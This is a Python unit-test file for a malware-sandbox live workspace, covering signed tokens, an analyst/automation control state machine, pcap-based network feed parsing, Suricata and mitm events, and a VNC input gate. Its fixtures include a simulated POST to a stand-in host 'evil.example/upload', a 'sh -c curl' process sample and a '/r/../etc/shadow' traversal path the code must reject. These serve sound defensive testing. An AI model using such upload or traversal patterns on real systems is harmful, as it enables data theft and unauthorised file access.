"""Tests for the live workspace (#4338): token kinds, the control state machine,
the live feed over a real pcap written packet by packet, the stream viewer,
guest monitor frames, Suricata and mitm lines, and the bridge's input gate and
reserved keys. Real files and sockets; no protocol mocks."""

import base64
import importlib.util
import json
import socket
import struct
import sys
import tempfile
import threading
import time
import unittest
import zlib
from pathlib import Path

HERE = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(HERE))


def load(name):
    spec = importlib.util.spec_from_file_location(name, HERE / f"{name}.py")
    module = importlib.util.module_from_spec(spec)
    sys.modules[name] = module
    spec.loader.exec_module(module)
    return module


live_common = load("live_common")
live_feed = load("live_feed")
# The host's country database is a live path: these tests run without one (#4172).
live_feed._GEO[:] = [None]
live_control = load("live_control")
bridge = load("live_bridge")

KEY = b"k" * 64


def token(kind="apiary-feed", mode="read", now=None, **extra):
    now = int(time.time()) if now is None else now
    payload = {
        "v": 1,
        "kind": kind,
        "run": "run_" + "a" * 16,
        "route": "linux-sandbox",
        "actor": "alice",
        "mode": mode,
        "iat": now,
        "exp": now + 60,
        "sess": now + 600,
        "nonce": "ab" * 16,
        **extra,
    }
    return live_common.sign(payload, KEY)


# --- packets ---------------------------------------------------------------------------


def csum(data: bytes) -> int:
    return 0


def ipv4(src, dst, proto, payload):
    total = 20 + len(payload)
    head = struct.pack(
        ">BBHHHBBH4s4s",
        0x45,
        0,
        total,
        1,
        0,
        64,
        proto,
        0,
        bytes(int(x) for x in src.split(".")),
        bytes(int(x) for x in dst.split(".")),
    )
    return head + payload


def tcp(sport, dport, seq, ack, flags, payload=b""):
    return struct.pack(">HHIIBBHHH", sport, dport, seq, ack, 5 << 4, flags, 65535, 0, 0) + payload


def udp(sport, dport, payload):
    return struct.pack(">HHHH", sport, dport, 8 + len(payload), 0) + payload


def eth(l3):
    return b"\x52\x54\x00\x00\x00\x01" + b"\x52\x54\x00\x00\x00\x02" + b"\x08\x00" + l3


class Pcap:
    def __init__(self, path: Path):
        self.handle = path.open("wb")
        self.handle.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 262144, 1))
        self.handle.flush()
        self.t = 1_700_000_000.0

    def add(self, frame: bytes, partial=False):
        self.t += 0.01
        rec = (
            struct.pack("<IIII", int(self.t), int((self.t % 1) * 1e6), len(frame), len(frame))
            + frame
        )
        self.handle.write(rec[: len(rec) // 2] if partial else rec)
        self.handle.flush()
        return rec

    def close(self):
        self.handle.close()


def dns_query(name, tid=0x1234, response=False, answer=None):
    q = (
        b"".join(bytes([len(p)]) + p.encode() for p in name.split("."))
        + b"\x00"
        + struct.pack(">HH", 1, 1)
    )
    flags = 0x8180 if response else 0x0100
    msg = struct.pack(">HHHHHH", tid, flags, 1, 1 if answer else 0, 0, 0) + q
    if answer:
        msg += (
            b"\xc0\x0c"
            + struct.pack(">HHIH", 1, 1, 60, 4)
            + bytes(int(x) for x in answer.split("."))
        )
    return msg


GUEST, SERVER = "198.18.0.2", "198.18.0.1"


def http_exchange(pcap: Pcap, body=b"hello world"):
    c, s = 40000, 80
    pcap.add(eth(ipv4(GUEST, SERVER, 6, tcp(c, s, 100, 0, 0x02))))
    pcap.add(eth(ipv4(SERVER, GUEST, 6, tcp(s, c, 500, 101, 0x12))))
    req = b"POST /upload?id=7 HTTP/1.1\r\nHost: evil.example\r\nContent-Length: 5\r\nUser-Agent: t\r\n\r\nABCDE"
    pcap.add(eth(ipv4(GUEST, SERVER, 6, tcp(c, s, 101, 501, 0x18, req[:30]))))
    pcap.add(eth(ipv4(GUEST, SERVER, 6, tcp(c, s, 101 + 30, 501, 0x18, req[30:]))))
    resp = (
        b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: %d\r\n\r\n" % len(body)
        + body
    )
    pcap.add(eth(ipv4(SERVER, GUEST, 6, tcp(s, c, 501, 101 + len(req), 0x18, resp))))
    pcap.add(eth(ipv4(GUEST, SERVER, 6, tcp(c, s, 101 + len(req), 501 + len(resp), 0x11))))
    return req, resp


# --- tests -----------------------------------------------------------------------------


class TokenKinds(unittest.TestCase):
    def test_feed_and_control_tokens_are_their_own_kinds(self):
        self.assertEqual(live_common.verify(token(), KEY, kind="apiary-feed")["mode"], "read")
        with self.assertRaises(live_common.TokenError):
            live_common.verify(token(), KEY)  # a feed token never opens the screen
        with self.assertRaises(live_common.TokenError):
            live_common.verify(token("apiary-live", "interact"), KEY, kind="apiary-feed")
        ctl = token("apiary-ctl", "control", action="extend", seconds=120)
        self.assertEqual(live_common.verify(ctl, KEY, kind="apiary-ctl")["seconds"], 120)
        for bad in (
            {"action": "reboot"},
            {"action": "extend", "seconds": 0},
            {"action": "extend", "seconds": 9999},
        ):
            with self.assertRaises(live_common.TokenError):
                live_common.verify(token("apiary-ctl", "control", **bad), KEY, kind="apiary-ctl")

    def test_feeds_are_checked_when_published(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = live_common.publish_active(
                "linux-sandbox",
                run_id="run_" + "a" * 16,
                job="j1",
                interactive=True,
                vnc={"kind": "libvirt", "domain": "d1"},
                ends_by=time.time() + 60,
                directory=Path(tmp),
                feeds={"pcap": "/r/net.pcap", "unknown": "/x", "guest_net": "198.18.0.2"},
                control={"control_mode": "hybrid", "duration": 60, "secret": 1},
            )
            state = json.loads(path.read_text())
            self.assertEqual(state["feeds"], {"pcap": "/r/net.pcap", "guest_net": "198.18.0.2"})
            self.assertNotIn("secret", state["control"])
            with self.assertRaises(ValueError):
                live_common.publish_active(
                    "linux-sandbox",
                    run_id="run_" + "a" * 16,
                    job="j1",
                    interactive=True,
                    vnc={"kind": "libvirt", "domain": "d1"},
                    ends_by=1,
                    directory=Path(tmp),
                    feeds={"pcap": "/r/../etc/shadow"},
                )


class ControlMachine(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = Path(self.tmp.name)
        self.keys = []

    def tearDown(self):
        self.tmp.cleanup()

    def make(self, mode="hybrid", now=1000.0, **kw):
        args = {
            "route": "linux-sandbox",
            "run_id": "run_" + "b" * 16,
            "domain": "d1",
            "control_mode": mode,
            "duration": 120,
            "extend_max": 300,
            "idle_fallback": 60,
            "boot_allowance": 20,
            "actions": self.dir / "actions.jsonl",
            "now": now,
            "sender": lambda d, k: self.keys.append(k) or True,
            "directory": self.dir,
        }
        args.update(kw)
        return live_control.Control(**args)

    def request(self, action, seconds=0, run="run_" + "b" * 16):
        live_common.append_request(
            "linux-sandbox",
            {"run_id": run, "action": action, "seconds": seconds, "actor": "alice"},
            self.dir,
        )

    def actions(self):
        return [
            json.loads(x)["action"] for x in (self.dir / "actions.jsonl").read_text().splitlines()
        ]

    def test_hybrid_take_and_hand_back(self):
        ctl = self.make()
        self.assertEqual(ctl.mode, "automation")
        self.request("take")
        ctl.tick(1001)
        self.assertEqual((ctl.mode, self.keys), ("analyst", ["KEY_F13"]))
        self.request("release")
        ctl.tick(1002)
        self.assertEqual((ctl.mode, self.keys[-1]), ("automation", "KEY_F14"))
        state = live_common.read_control("linux-sandbox", "run_" + "b" * 16, self.dir)
        self.assertEqual(state["mode"], "automation")
        self.assertEqual(self.actions(), ["session", "take-control", "hand-back"])

    def test_add_time_is_capped_and_the_deadline_stops(self):
        ctl = self.make()
        self.assertEqual(ctl.ends_by, 1000 + 20 + 120)
        self.request("extend", 200)
        self.request("extend", 200)
        self.request("extend", 60)
        ctl.tick(1001)
        self.assertEqual(ctl.ends_by, ctl.cap_ends_by)
        self.assertEqual(self.actions()[-3:], ["extend", "extend", "refused"])
        ctl.tick(ctl.cap_ends_by + 1)
        self.assertTrue(ctl.stopping)
        self.assertEqual(self.keys[-1], "KEY_F15")
        self.request("take")
        ctl.tick(ctl.cap_ends_by + 2)
        self.assertEqual(self.actions()[-1], "refused")

    def test_a_reboot_moves_the_end_and_says_so(self):
        # #4431: the automation's reboot adds its allowance to the session.
        ctl = self.make(reboot_allowance=120)
        self.assertEqual(ctl.ends_by, 1000 + 20 + 120 + 120)
        self.assertEqual(ctl.cap_ends_by, ctl.ends_by + 300)
        ctl.write(1000)
        state = live_common.read_control("linux-sandbox", "run_" + "b" * 16, self.dir)
        self.assertEqual(state["reboot_allowance"], 120)
        ctl.tick(1000 + 20 + 120 + 1)
        self.assertFalse(ctl.stopping)
        ctl.tick(ctl.ends_by + 1)
        self.assertTrue(ctl.stopping)

    def test_no_reboot_publishes_zero(self):
        ctl = self.make()
        self.assertEqual(ctl.state(1000)["reboot_allowance"], 0)

    def test_manual_falls_back_to_automation_when_idle(self):
        ctl = self.make("manual")
        self.assertEqual(ctl.mode, "analyst")
        ctl.tick(1030)
        self.assertEqual(ctl.mode, "analyst")
        ctl.tick(1061)
        self.assertEqual((ctl.mode, self.keys), ("automation", ["KEY_F14"]))
        self.assertEqual(self.actions()[-1], "idle-fallback")

    def test_analyst_input_keeps_control(self):
        ctl = self.make("manual")
        live_common.touch_input("linux-sandbox", self.dir)
        ctl.tick(time.time() + 30)
        self.assertEqual(ctl.mode, "analyst")

    def test_automatic_runs_refuse_control_and_do_not_stop_the_guest(self):
        ctl = self.make("automatic")
        self.request("extend", 60)
        self.request("stop")
        ctl.tick(1001)
        ctl.tick(5000)
        self.assertEqual(self.keys, [])
        self.assertEqual(self.actions()[1:], ["refused", "refused"])

    def test_requests_of_another_run_are_ignored(self):
        ctl = self.make()
        self.request("stop", run="run_" + "c" * 16)
        ctl.tick(1001)
        self.assertFalse(ctl.stopping)


class FeedOverPcap(unittest.TestCase):
    def test_connections_dns_and_http_arrive_as_the_file_grows(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "net.pcap"
            pcap = Pcap(path)
            feed = live_feed.Feed(
                {
                    "route": "linux-sandbox",
                    "run_id": "run_x",
                    "feeds": {"pcap": str(path), "guest_net": GUEST},
                }
            )
            self.assertEqual(feed.poll(time.time()), [])
            pcap.add(eth(ipv4(GUEST, SERVER, 17, udp(5353, 53, dns_query("evil.example")))))
            pcap.add(
                eth(
                    ipv4(
                        SERVER,
                        GUEST,
                        17,
                        udp(
                            53, 5353, dns_query("evil.example", response=True, answer="198.18.0.1")
                        ),
                    )
                )
            )
            events = feed.poll(time.time())
            dns = [e for e in events if e["k"] == "dns"]
            self.assertEqual([d["response"] for d in dns], [False, True])
            self.assertEqual(dns[1]["answers"][0]["value"], "198.18.0.1")
            req, resp = http_exchange(pcap)
            # A record cut in half by the writer waits for the rest.
            rec = pcap.add(
                eth(ipv4(GUEST, SERVER, 17, udp(5353, 53, dns_query("late.example")))), partial=True
            )
            events = feed.poll(time.time())
            http = [e for e in events if e["k"] == "http"]
            done = [e for e in events if e["k"] == "http_response"]
            self.assertEqual(len(http), 1)
            self.assertEqual(
                (http[0]["method"], http[0]["url"]), ("POST", "http://evil.example/upload?id=7")
            )
            self.assertEqual(base64.b64decode(http[0]["req_body_preview"]), b"ABCDE")
            self.assertEqual(done[0]["status"], 200)
            self.assertEqual(base64.b64decode(done[0]["resp_body_preview"]), b"hello world")
            conns = [e for e in events if e["k"] == "conn"]
            self.assertEqual(conns[0]["client"], f"{GUEST}:40000")
            pcap.handle.write(rec[len(rec) // 2 :])
            pcap.handle.flush()
            late = feed.poll(time.time())
            self.assertTrue(any(e["k"] == "dns" and e["qname"] == "late.example" for e in late))
            pcap.close()
            # The stream viewer: both sides, message by message, from the start.
            dump = live_feed.stream_dump(path, http[0]["conn"], GUEST)
            self.assertEqual([m["dir"] for m in dump["messages"]], ["out", "in"])
            self.assertEqual(base64.b64decode(dump["messages"][0]["data"]), req)
            self.assertEqual(base64.b64decode(dump["messages"][1]["data"]), resp)
            self.assertIn("error", live_feed.stream_dump(path, "tcp-00000000000000", GUEST))
            self.assertIn("error", live_feed.stream_dump(path, "../etc", GUEST))

    def test_hello_says_which_sources_are_missing(self):
        feed = live_feed.Feed(
            {"route": "windows-sandbox", "run_id": "run_x", "feeds": {"pcap": "/nonexistent.pcap"}}
        )
        sources = feed.hello()["sources"]
        self.assertTrue(sources["network"]["live"])
        self.assertFalse(sources["processes"]["live"])
        self.assertIn("telemetry channel", sources["processes"]["reason"])
        self.assertFalse(sources["registry"]["live"])
        self.assertFalse(sources["threats"]["live"])
        # #4370: with the guest's telemetry channel, processes, files and registry are live.
        live = live_feed.Feed(
            {
                "route": "windows-sandbox",
                "run_id": "run_x",
                "feeds": {"telemetry": "/nonexistent.jsonl"},
            }
        ).hello()["sources"]
        self.assertTrue(
            live["processes"]["live"]
            and live["files"]["live"]
            and live["registry"]["live"]
            and live["guest_network"]["live"]
        )
        self.assertIn("serial line", live["processes"]["note"])
        # #4369: with the run's Suricata log the Threats tab is live.
        eve = live_feed.Feed(
            {"route": "linux-sandbox", "run_id": "run_x", "feeds": {"eve": "/nonexistent/eve.json"}}
        ).hello()["sources"]
        self.assertTrue(eve["threats"]["live"])
        self.assertIn("rules are loaded", eve["threats"]["note"])

    def test_stats_from_domstats(self):
        values = iter(
            [
                {"cpu.time": "1000000000", "vcpu.current": "2", "balloon.rss": "2048"},
                {"cpu.time": "3000000000", "vcpu.current": "2", "balloon.rss": "4096"},
            ]
        )
        stats = live_feed.Stats("d1", reader=lambda d: next(values))
        self.assertIsNone(stats.sample(10.0)["cpu_pct"])
        second = stats.sample(12.0)
        self.assertEqual((second["cpu_pct"], second["rss_kib"]), (50.0, 4096))


class LineSources(unittest.TestCase):
    def frame(self, event):
        raw = json.dumps(event).encode()
        return b"[  3.1] junk APIARY1 %08x %s" % (
            zlib.crc32(raw) & 0xFFFFFFFF,
            base64.b64encode(raw),
        )

    def test_guest_frames_are_checked(self):
        good = live_feed.guest_event(
            self.frame({"k": "proc", "pid": 42, "ppid": 1, "cmd": "sh -c curl x", "evil": "x"})
        )
        self.assertEqual((good["k"], good["pid"], good["cmd"]), ("proc", 42, "sh -c curl x"))
        self.assertNotIn("evil", good)
        bad = (
            self.frame({"k": "proc", "pid": 42})
            .replace(b"APIARY1 ", b"APIARY1 0")
            .replace(b"APIARY1 0", b"APIARY1 ", 1)
        )
        tampered = bytearray(self.frame({"k": "proc", "pid": 42}))
        tampered[-3] ^= 1
        self.assertIsNone(live_feed.guest_event(bytes(tampered)))
        self.assertIsNone(live_feed.guest_event(self.frame({"k": "shell", "cmd": "x"})))
        self.assertIsNone(live_feed.guest_event(b"no frame here"))
        self.assertIsNotNone(bad)

    def test_eve_alerts_and_mitm_flows(self):
        alert = live_feed.eve_event(
            json.dumps(
                {
                    "event_type": "alert",
                    "src_ip": "10.10.10.2",
                    "src_port": 4000,
                    "dest_ip": "1.2.3.4",
                    "dest_port": 80,
                    "proto": "TCP",
                    "alert": {"signature": "ET MALWARE x", "severity": 1, "signature_id": 7},
                }
            ).encode()
        )
        self.assertEqual((alert["level"], alert["sid"]), ("high", 7))
        # #4369: the whole EVE record rides along for the detail view.
        self.assertEqual(alert["raw"]["alert"]["signature"], "ET MALWARE x")
        self.assertEqual(alert["raw"]["dest_port"], 80)
        big = live_feed.eve_event(
            json.dumps(
                {
                    "event_type": "alert",
                    "src_ip": "10.10.10.2",
                    "dest_ip": "1.2.3.4",
                    "payload": "A" * 200000,
                    "packet": "B" * 10,
                    "http": {"hostname": "x.example", "http_response_body": "C" * 10},
                    "alert": {"signature": "big", "severity": 2},
                }
            ).encode()
        )
        self.assertNotIn("payload", big["raw"])
        self.assertEqual(big["raw"]["http"], {"hostname": "x.example"})
        self.assertEqual(big["raw"]["_dropped"], ["packet", "payload", "http.http_response_body"])
        self.assertIsNone(live_feed.eve_event(b'{"event_type": "flow"}'))
        flow = live_feed.mitm_events(
            json.dumps(
                {
                    "kind": "http",
                    "method": "GET",
                    "url": "https://x.example/a",
                    "status": 200,
                    "request_headers": [["Host", "x.example"]],
                    "response_body": {"size": 3, "preview_b64": "YWJj"},
                }
            ).encode(),
            1,
        )
        self.assertEqual(
            (flow["source"], flow["status"], flow["resp_body_preview"]), ("mitm", 200, "YWJj")
        )

    def test_line_follower_keeps_partial_lines(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "a.jsonl"
            path.write_bytes(b'{"a": 1}\n{"b"')
            follower = live_feed.LineFollower(path)
            self.assertEqual(follower.lines(), [b'{"a": 1}'])
            with path.open("ab") as h:
                h.write(b": 2}\n")
            self.assertEqual(follower.lines(), [b'{"b": 2}'])


class BridgeGate(unittest.TestCase):
    def test_input_waits_while_the_automation_drives(self):
        with tempfile.TemporaryDirectory() as tmp:
            d = Path(tmp)
            run = "run_" + "d" * 16
            live_common.write_json_atomic(
                live_common.control_path("linux-sandbox", "state.json", d),
                {"run_id": run, "controllable": True, "mode": "automation", "stopping": False},
            )
            gate = bridge.InputGate(True, route="linux-sandbox", run_id=run, control_dir=d)
            self.assertFalse(gate.allow())
            self.assertEqual(gate.held, 1)
            live_common.write_json_atomic(
                live_common.control_path("linux-sandbox", "state.json", d),
                {"run_id": run, "controllable": True, "mode": "analyst", "stopping": False},
            )
            gate._mode = (0.0, False)
            self.assertTrue(gate.allow())
            self.assertTrue(live_common.control_path("linux-sandbox", "input", d).exists())
            # Without a control state (an older runner) input passes as before.
            legacy = bridge.InputGate(True, route="windows-sandbox", run_id=run, control_dir=d)
            self.assertTrue(legacy.allow())

    def test_reserved_keys_never_reach_the_guest(self):
        a, b = socket.socketpair()
        guest_a, guest_b = socket.socketpair()
        gate = bridge.InputGate(True)
        msgs = b"RFB 003.008\n" + b"\x01" + b"\x01"
        f13 = bytes([4, 1, 0, 0]) + (0xFFCA).to_bytes(4, "big")
        letter = bytes([4, 1, 0, 0]) + (0x61).to_bytes(4, "big")
        ext_scroll = bytes([255, 0, 0, 1]) + (0x61).to_bytes(4, "big") + (0x46).to_bytes(4, "big")
        a.sendall(msgs + f13 + letter + ext_scroll)
        a.close()
        t = threading.Thread(target=lambda: self._run(b, guest_a, gate))
        t.start()
        t.join(5)
        guest_a.close()
        received = b""
        while True:
            chunk = guest_b.recv(4096)
            if not chunk:
                break
            received += chunk
        self.assertIn(letter, received)
        self.assertNotIn(f13, received)
        self.assertNotIn(ext_scroll, received)
        self.assertEqual(gate.dropped, 2)

    def _run(self, client, guest, gate):
        try:
            bridge.client_to_guest(bridge.Reader(client), guest, gate)
        except bridge.Closed:
            pass

    def test_hellos(self):
        a, b = socket.socketpair()
        a.sendall(b"APIARY-STREAM/1 tok tcp-0123456789abcd\n")
        self.assertEqual(
            bridge.read_any_hello(b)[:2], ("APIARY-STREAM/1", ["tok", "tcp-0123456789abcd"])
        )
        a.sendall(b"APIARY-FEED/1 a b\n")
        with self.assertRaises(bridge.Refused):
            bridge.read_any_hello(b)


if __name__ == "__main__":
    unittest.main()
